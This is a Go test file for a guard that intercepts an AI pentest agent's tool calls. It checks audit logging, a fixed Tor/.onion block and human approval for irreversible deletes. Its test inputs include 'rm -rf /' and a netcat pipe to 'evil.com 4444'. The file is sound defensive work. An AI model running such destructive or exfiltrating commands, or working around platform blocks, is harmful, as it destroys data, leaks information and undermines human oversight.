package guard

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

// TestSystemBlockMessagePreservedIsBrainInput pins the platform-governance framing
// (systemBlockMessage) to its original Chinese bytes. That framing is the model-facing
// tool_result that steers the pentest agent away from bypassing an intercept block
// (see guard.go doc comment + the F14 保全判断). For the ask-block paths the same
// framed string also lands in the /api/audit record via g.record, so one string serves
// both the agent input and the audit display — it must NOT be translated, or benchmarked
// agent behavior could drift. This test fails if the framing is accidentally localized.
func TestSystemBlockMessagePreservedIsBrainInput(t *testing.T) {
	got := systemBlockMessage("<原因>")
	want := "【LIMINWALL 平台管控·非目标防御】此调用被平台拦截。原因：<原因>。此操作被禁止。"
	if got != want {
		t.Errorf("systemBlockMessage framing drifted (F14 頭脳の保全 — 原文を維持すること):\n got %q\nwant %q", got, want)
	}
}

var _ = hook.PreToolUse

// Tor の拒否は DB ルールではなく固定の床である。interceptor が無くても（＝利用者が
// 何も設定していなくても）必ず効き、拒否は監査ログに block として残る。
func TestTorFloorBlocksWithoutInterceptor(t *testing.T) {
	g := New()
	pre := func(tool string, input map[string]string) (bool, string) {
		raw, _ := json.Marshal(input)
		b, msg, _ := g.Hooks().PreToolUse(context.Background(), tool, raw)
		return b, msg
	}

	blocked := []struct {
		tool  string
		input map[string]string
	}{
		{"Bash", map[string]string{"command": "torsocks curl https://acme.com/"}},
		{"Bash", map[string]string{"command": "curl -x socks5h://127.0.0.1:9050 https://acme.com/"}},
		{"Bash", map[string]string{"command": "curl http://abcdefghijklmnop.onion/"}},
		{"shell_open", map[string]string{"command": "tor"}},
		{"shell_send", map[string]string{"text": "torify nmap -sT acme.com"}},
		{"WebFetch", map[string]string{"url": "http://abcdefghijklmnop.onion/"}},
		// 組み込みの Playwright MCP の実際のツール名（mcp__<server>__<tool>）。
		{"mcp__browser__browser_navigate", map[string]string{"url": "https://xyz.onion/login"}},
		// サーバー名・ツール名が違う MCP でも、url 引数は検査する。
		{"mcp__playwright__navigate", map[string]string{"url": "xyz.onion/login"}},
	}
	for _, c := range blocked {
		b, msg := pre(c.tool, c.input)
		if !b {
			t.Errorf("%s %v: want block, got allow", c.tool, c.input)
			continue
		}
		// エージェントが標的側の防御と誤解して迂回しないよう、プラットフォームの
		// 判断だと分かる枠（systemBlockMessage）で返ること。
		if want := systemBlockMessage(torBlockReason); msg != want {
			t.Errorf("%s: block message = %q, want %q", c.tool, msg, want)
		}
	}

	audit := g.Audit()
	if len(audit) != len(blocked) {
		t.Fatalf("audit entries = %d, want %d (one block row per refused call)", len(audit), len(blocked))
	}
	for i, e := range audit {
		if e.Action != "block" || e.Reason == "" {
			t.Errorf("audit[%d] = %+v, want action=block with a reason", i, e)
		}
	}
	if audit[0].Command != "torsocks curl https://acme.com/" {
		t.Errorf("audit must keep the refused command, got %q", audit[0].Command)
	}
}

// 柵は Tor だけを止める。普通の出口プロキシ、Tor ポートの有無を調べる診断、検知調査の
// 検索、.onion に文章として触れるだけの記録は通す。
func TestTorFloorAllowsOrdinaryWork(t *testing.T) {
	g := New()
	for _, c := range []struct {
		tool  string
		input map[string]string
	}{
		{"Bash", map[string]string{"command": "curl -x socks5://10.0.0.1:1080 https://acme.com/"}},
		{"Bash", map[string]string{"command": "nmap -p 9050,9150 acme.com"}},
		{"Bash", map[string]string{"command": `grep -rn '\.onion' access.log`}},
		{"WebFetch", map[string]string{"url": "https://acme.com/"}},
		{"mcp__browser__browser_navigate", map[string]string{"url": "https://acme.com/"}},
		{"mcp__browser__browser_type", map[string]string{"text": "see http://abcdefghijklmnop.onion/"}},
		{"record_finding", map[string]string{"detail": "page links to http://abcdefghijklmnop.onion/ — report to owner"}},
	} {
		raw, _ := json.Marshal(c.input)
		if b, msg, _ := g.Hooks().PreToolUse(context.Background(), c.tool, raw); b {
			t.Errorf("%s %v: want allow, got block (%s)", c.tool, c.input, msg)
		}
	}
}

// 取り消せない削除は、毎回、人が承認する。承認を聞く先（interceptor）が無いセッションでは、
// 聞けないので断る。
func TestAlwaysAskToolIsRefusedWithoutInterceptor(t *testing.T) {
	g := New()
	blocked, msg, _ := g.Hooks().PreToolUse(context.Background(), "delete_assets_by_host", []byte(`{"host":"example.com"}`))
	if !blocked {
		t.Fatal("delete_assets_by_host ran without anyone to approve it")
	}
	if !strings.Contains(msg, "平台") {
		t.Errorf("the refusal does not say it comes from the platform: %q", msg)
	}
}
